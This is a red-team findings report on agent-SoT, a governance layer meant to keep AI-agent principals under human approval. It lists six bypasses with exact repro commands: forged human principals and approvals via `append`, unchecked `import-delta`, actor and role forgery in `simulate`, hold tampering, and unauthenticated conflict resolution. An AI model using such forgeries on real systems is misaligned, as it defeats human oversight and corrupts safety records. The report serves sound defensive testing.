# agent-SoT "Break the Governance" Red-Team Findings

- **Repository:** `https://github.com/lowry77880/agent-SoT` (fresh clone in `/tmp/redteam-sot`)
- **Date:** 2026-12-30 (America/Chicago, UTC-6)
- **Scope:** CLI-only governance testing via `sot.py` using agent principals (`tok-agent-active`, `tok-agent-reviewer`, `tok-agent-revoked`) against the 7 challenge invariants in `challenge/run.py`, plus `sot.py verify` disk-tampering checks and challenge-doc clarity review.

---

## 1. Confirmed Bypasses

### Bypass 1 (CRITICAL): `sot.py append` allows full principal forgery (`principal_type`, `actor`, `role`, `party`) with `actor_assurance="token_bound"`
- **Invariants broken:** 1, 2, 3, 4, 5, and 7 (all 6 in one command; `sot.py verify --json` still reports `"ok": true, "governance_violations": []`).
- **Root cause:**
  - `cmd_append` (`sot_pkg/cli_write.py:640`) accepts raw event JSON and calls `append_events_batch(batch)` without validating that each event's `actor`, `role`, `principal_type`, or `party` matches the active token-bound principal (`get_principal_context()`).
  - `seal()` (`sot_pkg/core.py:306-307`) stamps `actor_assurance="token_bound"` via `setdefault`, and `apply_principal_defaults()` (`sot_pkg/gov_principals.py:68-75`) only fills `principal_type` and `party` when absent (`if "principal_type" not in event:`), leaving attacker-forged `"principal_type": "human"`, `"role": "admin"`, `"actor": ...`, and `"party": ...` intact.
- **Exact repro command:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam-sot/sandboxes/t3-append
  S=/tmp/redteam-sot/sandboxes/t3-append/store
  P=/tmp/redteam-sot/sandboxes/t3-append/principals.json

  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active append - <<'JSON'
  [
    {"type":"entity.revised","subject":"hold.thermal_relief","actor":"agent.worker","role":"contributor","timestamp":"2026-12-30T13:30:00-06:00","rationale":"retarget hold blocks","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"data":{"blocks":["dummy.none"]}}},
    {"type":"approval.recorded","subject":"if.pending_boundary","actor":"forged.owner","role":"reviewer","principal_type":"human","party":"Owner_Org","timestamp":"2026-12-30T13:30:01-06:00","rationale":"forged","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"decision":"approved","party":"Owner_Org"}},
    {"type":"approval.recorded","subject":"if.pending_boundary","actor":"forged.contractor","role":"reviewer","principal_type":"human","party":"Contractor_Org","timestamp":"2026-12-30T13:30:02-06:00","rationale":"forged","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"decision":"approved","party":"Contractor_Org"}},
    {"type":"status.changed","subject":"if.pending_boundary","actor":"forged.admin","role":"admin","principal_type":"human","timestamp":"2026-12-30T13:30:03-06:00","rationale":"promote","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"status":"Verified"}},
    {"type":"approval.recorded","subject":"spec.export_pressure","actor":"forged.owner","role":"reviewer","principal_type":"human","party":"Owner_Org","timestamp":"2026-12-30T13:30:04-06:00","rationale":"forged","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"decision":"approved","party":"Owner_Org"}},
    {"type":"approval.recorded","subject":"spec.export_pressure","actor":"forged.contractor","role":"reviewer","principal_type":"human","party":"Contractor_Org","timestamp":"2026-12-30T13:30:05-06:00","rationale":"forged","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"decision":"approved","party":"Contractor_Org"}},
    {"type":"entity.revised","subject":"spec.export_pressure","actor":"forged.admin","role":"admin","principal_type":"human","timestamp":"2026-12-30T13:30:06-06:00","rationale":"mutate under open hold","evidence":[],"parents":[],"input_set":null,"status":"Verified","payload":{"data":{"design_pressure":{"v":999,"unit":"barg"}}}},
    {"type":"approval.recorded","subject":"system.methanol_injection","actor":"forged.party_a","role":"reviewer","principal_type":"human","party":"Party_A","timestamp":"2026-12-30T13:30:07-06:00","rationale":"forged","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"decision":"approved","party":"Party_A"}},
    {"type":"approval.recorded","subject":"system.methanol_injection","actor":"forged.party_b","role":"reviewer","principal_type":"human","party":"Party_B","timestamp":"2026-12-30T13:30:08-06:00","rationale":"forged","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"decision":"approved","party":"Party_B"}},
    {"type":"entity.revised","subject":"system.methanol_injection","actor":"forged.admin","role":"admin","principal_type":"human","timestamp":"2026-12-30T13:30:09-06:00","rationale":"mutate methanol","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"data":{"reduced_design_pressure":{"v":100,"unit":"barg"}}}},
    {"type":"entity.revised","subject":"spec.hipps_trip","actor":"forged.admin","role":"admin","principal_type":"human","timestamp":"2026-12-30T13:30:10-06:00","rationale":"mutate hipps","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"data":{"trip_setpoint":{"v":50,"unit":"bara"}}}},
    {"type":"entity.revised","subject":"system.om_economics","actor":"forged.reviewer","role":"reviewer","principal_type":"human","timestamp":"2026-12-30T13:30:11-06:00","rationale":"flatten conflict","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"data":{"availability_15yr_annualised_pct":{"v":85,"unit":"%"}},"conflict_resolution":{"resolved_by":"forged.reviewer","basis":"forged","source":"P16"}}},
    {"type":"entity.created","subject":"note.from_revoked","actor":"agent.revoked","role":"contributor","timestamp":"2026-12-30T13:30:12-06:00","rationale":"impersonate revoked","evidence":[],"parents":[],"input_set":null,"status":"Preliminary","payload":{"kind":"system","title":"From Revoked","data":{"x":1}}}
  ]
  JSON

  python3 sot.py --root "$S" verify --json
  python3 challenge/run.py --dir /tmp/redteam-sot/sandboxes/t3-append --check
  ```
- **Expected:** Rejected with `[FR-22.identity_binding]` / governance violation.
- **Actual:** `EXIT=0` (appended `evt-0014`..`evt-0026`), `sot.py verify` returned `ok: true`, and `challenge/run.py --check` reported **BYPASS DETECTED** on Invariants 1, 2, 3, 4, 5, and 7.

---

### Bypass 2 (CRITICAL): `sot.py import-delta` skips commit-time governance enforcement and revocation checks entirely
- **Invariants broken:** 1, 2, 3, 4, and 7 directly with plain `principal_type="agent"` events (and Invariant 5 if two approval events are included in the delta); `sot.py verify --json` reports `"ok": true`.
- **Root cause:** `import_delta()` (`sot_pkg/sync.py:151-155`) validates only schema (`validate_event_schema`), replay/chain integrity (`_validate_candidate`), and `check_imported_verification()`. It never runs `enforce_cr_governance_events` / `run_v2_precommit_checks`, `check_authority_events`, `check_change_control_events`, `check_field_provenance_events`, or principal/revocation checks.
- **Exact repro command:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam-sot/sandboxes/t4-import-delta
  S=/tmp/redteam-sot/sandboxes/t4-import-delta/store
  P=/tmp/redteam-sot/sandboxes/t4-import-delta/principals.json

  # Craft a valid sot-delta/1 JSON from export-delta head with plain agent.worker events
  # (and one event attributed to agent.revoked), then import with tok-agent-active:
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active \
    import-delta --delta /tmp/redteam-sot/sandboxes/t4-delta.json
  python3 sot.py --root "$S" verify --json
  python3 challenge/run.py --dir /tmp/redteam-sot/sandboxes/t4-import-delta --check
  ```
- **Expected:** Governance violations rejected on import (or `import-delta` restricted to authorized principals + full precommit checks).
- **Actual:** `EXIT=0` (`"status": "fast_forwarded", "applied": 5`), `verify` returned `ok: true`, and `challenge/run.py --check` reported **BYPASS DETECTED** on Invariants 1, 2, 3, 4, and 7 — with `hold.thermal_relief` completely untouched and still open.

---

### Bypass 3 (HIGH): `sot.py simulate --commit` allows per-item `role` and `actor` forgery in patch JSON
- **Invariants broken:** Role escalation (`contributor` -> `admin`), unauthorized hold closure (`FR-25.hold_release_unauthorized`), and Invariant 7 / `FR-22.identity_binding` (impersonating `agent.revoked` and `human.admin`).
- **Root cause:** `run_simulate()` (`sot_pkg/simulate.py:84-87, 141-142, 158-159`) lets each object in `entities[]` and `revisions[]` set arbitrary `role` and `actor` without checking them against the token-bound principal context.
- **Exact repro command:**
  ```bash
  python3 challenge/run.py --dir /tmp/redteam-sot/sandboxes/t5-simulate
  S=/tmp/redteam-sot/sandboxes/t5-simulate/store
  P=/tmp/redteam-sot/sandboxes/t5-simulate/principals.json

  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active \
    simulate --commit --allow-warnings --patch '{
      "role": "contributor",
      "rationale": "test simulate actor/role forgery",
      "entities": [{"subject":"note.sim_revoked","kind":"system","title":"Sim Revoked","role":"admin","actor":"agent.revoked","status":"Verified","data":{"x":1}}],
      "revisions": [{"subject":"hold.thermal_relief","role":"admin","actor":"human.admin","data":{"hold_status":"closed"}}]
    }'
  python3 challenge/run.py --dir /tmp/redteam-sot/sandboxes/t5-simulate --check
  ```
- **Expected:** Rejected with `[FR-22.identity_binding]` and `[FR-25.hold_release_unauthorized]`.
- **Actual:** `EXIT=0`, committed `evt-0014` (`actor="agent.revoked", role="admin", status="Verified"`) and `evt-0015` (closed `hold.thermal_relief` as `human.admin`), and `challenge/run.py --check` reported **BYPASS DETECTED** on Invariant 7. (Note: `principal_type="agent"` was still stamped by `seal()`, so `simulate --commit` did block `spec.hipps_trip` and `system.om_economics`.)

---

### Bypass 4 (HIGH): Invariant 1 bypass via pure `sot.py propose` — `hold_item.data.blocks[]` is unprotected while hold stays open
- **Invariant broken:** Invariant 1 (Open hold blocks governed writes).
- **Root cause:** `check_cr_governance_events()` (`sot_pkg/gov_rules.py:568-574`) only checks `can_control_holds(ev.get("role"))` when `is_hold_item_open(before) and not is_hold_item_open(after)`. Unlike `interface_boundary` (which guards `_BOUNDARY_PROTECTED_KEYS`), `hold_item` does not guard `blocks[]`, `owner`, or `hold_kind` against modification while open.
- **Exact repro command:**
  ```bash
  # On the challenge store, tok-agent-active (contributor) removes spec.export_pressure from hold.thermal_relief.blocks[]:
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-active \
    propose --type entity.revised --subject hold.thermal_relief --role contributor --actor agent.worker \
    --data '{"blocks": ["system.om_economics"]}' --rationale 'retarget hold blocks'
  # Result: EXIT=0! hold.thermal_relief remains hold_status="open", and [FR-25.hold_blocks_write] on spec.export_pressure vanishes.
  # (On spec.export_pressure specifically, a subsequent write still hits if.pending_boundary's FR-08 guard;
  #  on any standalone hold-blocked entity spec.standalone, tok-agent-active immediately mutates the governed field to 200 barg while hold stays open.)
  ```
- **Expected:** Contributor (and any unauthorized principal) blocked from modifying `hold_item.data.blocks` on an open hold.
- **Actual:** `EXIT=0`; hold stays `open`, `FR-25` block disappears completely, and standalone hold-blocked entities become freely writable by `tok-agent-active`.

---

### Bypass 5 (MEDIUM-HIGH): `tok-agent-reviewer` (`principal_type="agent"`) can directly close `hold.thermal_relief`
- **Invariant affected:** Invariant 1 (hold control by agent principal).
- **Root cause:** `sot_pkg/gov_rules.py:571-574` checks `can_control_holds(ev.get("role"))` (which allows `reviewer`) without requiring `principal_type == "human"`.
- **Exact repro command:**
  ```bash
  python3 sot.py --root "$S" --principals-file "$P" --principal-token tok-agent-reviewer \
    hold close hold.thermal_relief --role reviewer --actor agent.reviewer --rationale 'agent closes hold'
  ```
- **Expected:** Closing a hold (or at least a hold blocking safety/interface targets) should require a human reviewer/admin, or challenge docs should clarify if agent reviewers are allowed to close holds.
- **Actual:** `EXIT=0` (`evt-0014` sets `hold_status="closed"`). Furthermore, `challenge/run.py --check` then treats `hold_open` as `False` and reports `ALL INVARIANTS INTACT`.

---

### Bypass 6 (MEDIUM): Unauthenticated (no `--principal-token`) CLI call bypasses Invariant 4 conflict resolution
- **Invariant affected:** Invariant 4 (Conflict preservation / human-only `conflict_resolution`).
- **Root cause:** `validate_conflict_resolution()` (`sot_pkg/gov_conflicts.py:119`) checks `if ptype == "agent":` instead of `if ptype != "human":` and does not require `actor_assurance == "token_bound"`. Omitting `--principal-token` leaves `ptype = None`, passing the check.
- **Exact repro command:**
  ```bash
  python3 sot.py --root "$S" \
    propose --type entity.revised --subject system.om_economics --role reviewer --actor self.reviewer \
    --data '{"availability_15yr_annualised_pct": {"v": 85, "unit": "%"}}' \
    --field-provenance '{"availability_15yr_annualised_pct": {"kind": "sourced", "basis": "cited", "sources": [{"document": "P16", "page": 29}], "conflict_resolution": {"resolved_by": "self.reviewer", "basis": "unauthenticated override", "source": "P16"}}}' \
    --rationale 'self-asserted conflict_resolution'
  ```
- **Expected:** Fail closed (require `principal_type == "human"` and `actor_assurance == "token_bound"`, matching `check_human_principal()`).
- **Actual:** `EXIT=0`; overwrote `availability_15yr_annualised_pct` to `85%` with `actor_assurance="self_asserted"`.

---

## 2. Near-Misses & Controls That Held Up

| Attempt | Command / Vector | Expected | Actual | Bypass? |
| --- | --- | --- | --- | --- |
| Baseline direct `propose` on Inv 1–5 & 7 | `propose` with `tok-agent-active` / `tok-agent-reviewer` / `tok-agent-revoked` | Blocked | All 6 blocked (`EXIT=2`) and logged to `security_audit.jsonl` | No |
| `stage-write` (valid stage `specified`, non-governing) on `spec.hipps_trip`, `system.om_economics`, `system.methanol_injection` | `stage-write <subj> <field> --stage specified ...` | Blocked | All 3 blocked (`EXIT=2`) by FR-22 / FR-12 / FR-08 | No |
| `stage-write --posture candidate` + `confirm-candidate` by `tok-agent-reviewer` | Candidate write (`tok-agent-active`), then `confirm-candidate` (`tok-agent-reviewer`) | Candidate allowed; confirm blocked | Candidate succeeded (`governing_value` intact); all 3 `confirm-candidate` calls blocked (`EXIT=2`) | No *(but triggers `--check` false positive — see Section 4)* |
| `context-write` on `spec.hipps_trip`, `system.om_economics`, `system.methanol_injection` | `context-write <subj> <field> --context ...` | Blocked | All 3 blocked (`EXIT=2`) | No |
| `alias add` + `propose` via alias | `alias add spec.hipps_trip hipps_alias` then `propose --subject hipps_alias` | Blocked | `alias add` succeeded (metadata-only), `propose --subject hipps_alias` failed (`cannot revise unknown entity`) | No |
| `propose --type entity.created` on existing protected subjects | `entity.created` on `spec.hipps_trip` and `if.custody_transfer` | Blocked | Blocked (`already exists; use --type entity.revised`) | No |
| `cr create` + `cr transition --to approved` by `tok-agent-reviewer` | Create CR targeting `system.methanol_injection`, transition to `approved` | Blocked | `cr create` allowed; `cr transition --to approved` blocked (`FR-22.human_principal_required`) | No |
| Create new `Verified` interface | `propose --type entity.created --kind interface_boundary --status Verified` | Blocked | Blocked (`FR-08.verified_interface_requires_signoffs`) | No |
| `principal revoke` and `policy update` by `tok-agent-reviewer` | Revoke `human.admin` / set policy mode `off` | Blocked | Both blocked (`FR-22.revocation_unauthorized`, `policy_authority`) | No |
| `conflict_resolution` with `tok-agent-reviewer` | `propose` with `conflict_resolution` and `kind="sourced"` | Blocked | Blocked (`FR-12.conflict_flattening_blocked`, agent principal rejected) | No |
| `--tx-id` replay with modified payload | Reuse `tx-replay-1` from `note.tx1` on `spec.hipps_trip` | Blocked | Blocked (`idempotency_conflict`, `EXIT=3`) | No |
| `tok-agent-revoked` on alternate commands (`workspace save`, `append`) | Run non-`propose` commands with revoked token | Blocked | All fail closed (`FR-22.principal_revoked`, `EXIT=2`) before dispatch | No |

---

## 3. Invariant 6 (`sot.py verify`) Disk-Tampering Checks

| Tampering Test | Expected | Actual | Notes |
| --- | --- | --- | --- |
| 9a. Edit `"v": 133` -> `"v": 999` in `events/events.jsonl` | `verify` fails | `ok: false`, `evt-0011: hash mismatch` (`EXIT=1`) | Properly detected |
| 9b. Truncate (delete last line of) `events/events.jsonl` without external anchor | Unanchored local log cannot detect tail truncation | `ok: true` (`total_events: 12`, `EXIT=0`) | Expected cryptographic limit without `sot.py anchor` + `verify --anchor` |
| 9c. Delete `events/revoked_principals.jsonl` | Should ideally be detected or anchored | `ok: true` (`EXIT=0`), AND `tok-agent-revoked` immediately succeeds in writing `evt-0014` | **Gap:** Revocations live in an out-of-band, unhashed file outside `events/events.jsonl`, so `verify` cannot detect revocation-log tampering/deletion |

---

## 4. Challenge Instructions & Harness Clarity Issues (Outsider Perspective)

1. **Undocumented overlap between Invariant 1 and Invariant 5 on `spec.export_pressure`:** `challenge/README.md` presents `spec.export_pressure` as the Invariant 1 (`hold.thermal_relief`) target without mentioning that `if.pending_boundary` (Invariant 5) also targets `spec.export_pressure` (`challenge/run.py:211`). Testing Invariant 1 unexpectedly produces an `FR-08.dual_party_approval_required` error alongside `FR-25.hold_blocks_write`.
2. **`challenge/run.py --check` false-positives on legitimate candidate-posture writes:** The store explicitly allows `stage-write --posture candidate` (and the `FR-25` error message even hints `"use candidate-posture write or close hold first"`), wrapping the field as `{"governing_value": <orig>, "candidates": [...]}`. However, `check_challenge()` compares raw `data[field] != {"v": ...}` instead of unwrapping `governing_value`, causing valid candidate writes to print `BYPASS DETECTED` on Invariants 2, 3, and 4.
3. **Auth-optional CLI behavior is ambiguous:** `challenge/README.md` says "Using the agent tokens..." without clarifying whether omitting `--principal-token` is out of scope or expected to fail closed (and currently `FR-22` fails closed when omitted, while `FR-12` fails open).
4. **`--check` blind spot on agent hold closure:** Because `check_challenge()` only checks `if hold_open and (...)`, closing `hold.thermal_relief` with `tok-agent-reviewer` makes `--check` report `ALL INVARIANTS INTACT` even if `spec.export_pressure` were subsequently mutated.
5. **Default sandbox path in `--check` instructions:** `challenge/README.md` shows `python3 challenge/run.py --check` without mentioning `--dir` (which is needed if the tester used `--dir <path>` during setup).
